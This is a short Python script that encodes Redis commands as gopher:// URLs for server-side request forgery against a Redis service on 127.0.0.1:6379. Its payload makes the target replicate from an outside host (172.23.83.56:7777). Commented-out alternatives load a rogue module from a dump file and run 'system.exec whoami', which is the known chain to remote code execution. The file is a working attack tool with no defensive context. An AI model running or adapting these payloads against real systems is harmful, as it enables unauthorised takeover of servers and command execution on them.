import urllib.parse
import re
from argparse import *

def gopher_encode(host, port, request):
    request = re.sub(r"\r?\n", "\r\n", request)
    result = urllib.parse.quote(request)
    return f"gopher://{host}:{port}/_{result}"

if(__name__ == "__main__"):
    
    host = "127.0.0.1" # target
    port = "6379"
    encode = True # whether to urlencode after gopher_encode
    
    content = """slaveof 172.23.83.56 7777\r\nquit"""
    # content = """module load ./dump.rdb\r\nquit"""
    # content = """system.exec whoami\r\nquit"""
        
    res = gopher_encode(host, port, content)
    
    if(encode):
        res = urllib.parse.quote(res)
        
    print(res)
    